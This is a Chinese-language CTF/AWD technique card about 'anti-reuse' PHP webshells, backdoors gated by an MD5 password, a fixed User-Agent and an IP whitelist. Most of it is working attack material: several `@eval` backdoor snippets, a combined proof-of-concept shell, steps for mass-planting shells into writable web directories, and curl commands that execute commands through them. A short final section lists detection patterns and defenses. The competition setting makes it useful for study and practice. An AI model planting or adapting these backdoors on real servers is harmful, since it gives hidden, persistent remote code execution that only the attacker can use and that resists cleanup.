---
id: ctf-web-awd-webshell-md5-ua-ip-reuse-gate
title: AWD 批量种马的防复用门禁：MD5 口令 + User-Agent + IP 白名单三重校验的专属 WebShell
type: scenario
domain: ctf
path: ctf/web
technique: awd-webshell-md5-ua-ip-reuse-gate
aliases:
- MD5 验证木马
- IP 验证木马
- 防复用 webshell
- AWD 种马防偷
- User-Agent 校验马
- header 回显 flag
tags:
- ctf
- awd
- webshell
- php
- access-control
- md5
- user-agent
- ip-whitelist
cve: []
severity: low
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V700
  verified_at: '2026-11-13T20:30:47+08:00'
  notes: 已逐片段对照原文核对：shell4/shell5/shell6 的 MD5、User-Agent、REMOTE_ADDR 校验与原文一致；md5('rcoil')=d8d1a1efe0134e2530f503028a825253、md5('y0range857')=6daf17e539bf44591fad8c81b4a293d7 均验证正确。修正：利用步骤中 MD5+UA 马 curl 原写 pass=y0range857，与片段哈希 d8d1...（rcoil）不符，已改为 pass=rcoil 并加注。未验证点：三重门禁组合写法为作者合成（原文为三个独立片段，卡内已说明），未实机执行；本篇2张图为文件名卡的 ls/rm 截图，与本卡无关；frontmatter 无 sources/source_url；原文未标注版本，未设 affected_versions。dedup：Godzilla 流量解密/AWD 共享密钥重放/AWD 批量扫描卡均非同一条链，保留。
---

## 一句话结论

AWD 中把同一份 webshell 批量种到多台靶机后，其他队伍只要在自己机器上发现该文件，就能分析出口令并连接你种在别处的同款马偷 flag；在 `eval` 前加 MD5 口令校验、`User-Agent` 校验和 `REMOTE_ADDR` IP 白名单，可以把马变成“只有你知道口令、用指定 UA、从你的 IP 访问才生效”的专属后门，显著提高对手捡马复用的成本。

## 原理

- **AWD 同构与批量种马的副作用**：各队靶机镜像相同、你的马被投放到多个目标，文件名/路径/口令往往完全一致；任一对手拿到你留下的马文件，就能读出连接方式并去连你种在其他靶机上的同一份马，等于替对手打工。
- **MD5 口令校验**：文件里只存 `md5($_POST['pass']) == '<hash>'`，不出现明文口令；访问者必须知道口令原文才能进入 `eval`。对手即使拿到文件，也要先爆破/查表还原 hash；口令足够随机时成本明显上升。局限是弱口令的 MD5 容易被反查，且能改文件的人可直接绕过去掉校验。
- **User-Agent 校验**：在口令之外要求 `$_SERVER['HTTP_USER_AGENT'] == 'flag'` 之类的固定值，普通浏览器/扫描器/对手随手用工具连接时 UA 不匹配，不执行任何代码；攻击者自己用 `curl -A 'flag'` 或自定义客户端才能命中。
- **IP 白名单**：要求 `$_SERVER['REMOTE_ADDR'] === '<你的IP>'` 才 `eval`；`REMOTE_ADDR` 来自 TCP 连接对端，客户端无法用 `X-Forwarded-For` 伪造（除非目标前面有反向代理且应用信任该头）。这样即使口令泄露，其他队伍的请求也不生效。
- **为什么有效**：三层校验都发生在 `eval` 之前，任一不满足即静默不执行；对手要复用必须同时具备口令、UA 与你的出口 IP 三个条件，或者直接修改文件内容（需要再次拿到文件写权限）。
- **边界**：校验只控制“谁能用”，不隐藏文件本身，也不改变 eval 特征，防守方/对手仍可通过文件扫描发现木马；IP 白名单在你换网络/NAT 出口变化时失效；UA 可被知道后伪造；能写入该目录的人可直接改掉门禁代码。因此它是提高成本的障碍，不是安全边界。

## 触发条件

- AWD/多靶机场景，攻击者把同一 webshell 批量投放到多台主机，且预期部分主机上会被对手发现文件。
- 各靶机的 Web 目录可写、木马可执行，攻击者能按需生成/更新马文件。
- 攻击者有一个相对固定的出口 IP（或愿意每次按当前 IP 重新种马），并能自定义 HTTP 客户端（`curl -A` 等）。
- 对手的复用方式是“拿到文件后原样连接”，而非直接改写文件或分析后重建。

## 利用步骤

1. 选一个随机口令（如 `y0range857`），本地计算 MD5：`echo -n 'y0range857' | md5sum`，得到哈希写入马文件，文件中不保留明文。
2. 生成带门禁的 webshell（按需叠加 UA/IP 校验）：
   ```php
   <?php
   // MD5 口令 + 命令执行
   if(md5($_POST['passwd'])=="6daf17e539bf44591fad8c81b4a293d7"){@eval($_REQUEST['cmd']);}
   ?>
   ```
   ```php
   <?php
   // MD5 口令 + UA 校验 + header 回显
   echo 'hello';
   if(md5($_POST['pass'])=='d8d1a1efe0134e2530f503028a825253')//rcoil
   if (@$_SERVER['HTTP_USER_AGENT'] == 'flag'){
       $test='flag';
       header("flag:$test");
   }
   ?>
   ```
   ```php
   <?php
   // IP 白名单
   $ip="x.x.x.x"; // 自己的出口 IP
   if ($_SERVER['REMOTE_ADDR']===$ip)
   {
       @eval($_POST["cmd"]);
   }
   ?>
   ```
3. 把马批量投放到目标 Web 可写目录，文件名可与点/短横线隐藏技巧组合（见关联卡）。
4. 使用时按门禁要求连接：
   ```bash
   # MD5 口令马
   curl -s 'http://target/shell.php' -d "passwd=y0range857&cmd=cat /flag"
   # MD5 + UA 马（该片段哈希 d8d1... 对应口令 rcoil）
   curl -s -A 'flag' 'http://target/shell.php' -d "pass=rcoil"
   # IP 白名单马（从白名单 IP 发起）
   curl -s 'http://target/shell.php' -d 'cmd=cat /flag'
   ```
5. 确认命中：口令错误时不执行（无输出/无副作用），UA/IP 不匹配时同样静默；换用正确条件后得到命令回显或 header 中的 flag。

## PoC

三重门禁的最小组合（按需叠加）：

```php
<?php
$ip = "203.0.113.10";                 // 自己的出口 IP
if (md5($_POST['pass']) === '6daf17e539bf44591fad8c81b4a293d7'   // pass=y0range857
    && $_SERVER['HTTP_USER_AGENT'] === 'flag'
    && $_SERVER['REMOTE_ADDR'] === $ip) {
    @eval($_POST['cmd']);
}
?>
```

连接：

```bash
curl -s -A 'flag' 'http://target/shell.php' \
  --data-urlencode 'pass=y0range857' \
  --data-urlencode 'cmd=cat /flag'
```

说明：原文给出的是 MD5 马、MD5+UA+header 回显马、IP 白名单马三个独立片段，本卡将其组合为一条链；组合写法未在原文逐字验证。

## 变体与关联

- 变体：用 `$_REQUEST` 而非 `$_POST` 接收参数；参数名随机化（每个靶机不同名）让对手的通用扫描/复用脚本失效。
- 变体：`header("flag:".file_get_contents('/tmp/flag'))` 把 flag 放进响应头而不是 body，减少 body 关键字告警与肉眼可见性（原文权限维持段的思路）。
- 关联：[[ctf-web-awd-shared-secret-batch-replay]]（对手视角的“同构靶机共享密钥批量重放”，本卡正是针对“你的马被别人复用”的防护面）；[[pentest-persistence-php-self-deleting-loop-webshell]]（不死马同样常用 md5 口令门禁）；[[web-generic-file-upload-encrypted-webshell-av-bypass]]（更强的加密马/冰蝎方案，可替代静态门禁）。
- 边界：门禁不改变 eval 特征也不隐藏文件；能读取文件的人可以爆破弱口令或直接改写；IP 固定性差、UA 可伪造；不要把它当安全边界。

## 检测与防御

- 检测：webshell 查杀不应依赖明文口令特征——`md5($_POST[...])`/`md5($_GET[...])` 与 `eval`/`assert` 同现、`$_SERVER['REMOTE_ADDR']`/`HTTP_USER_AGENT` 与 `eval` 同现都是高可疑组合；同时结合 `@eval($_POST/$_REQUEST)`、`assert`、变量函数等 sink 做内容扫描。
- 检测：响应头出现 `flag:` 等异常自定义头、正常业务不应出现的 403/静默差异，可作为排查线索；访问日志中同一文件被少量固定 UA/IP 访问也可辅助定位。
- 防御：Web 目录禁止脚本写入，上传落点不可执行；对 Web 根目录做文件完整性与内容扫描（gated 马仍是恶意文件）；及时清除对手投放的马并轮换队伍凭据；AWD 中不要复用自己实验室的固定口令/URL。
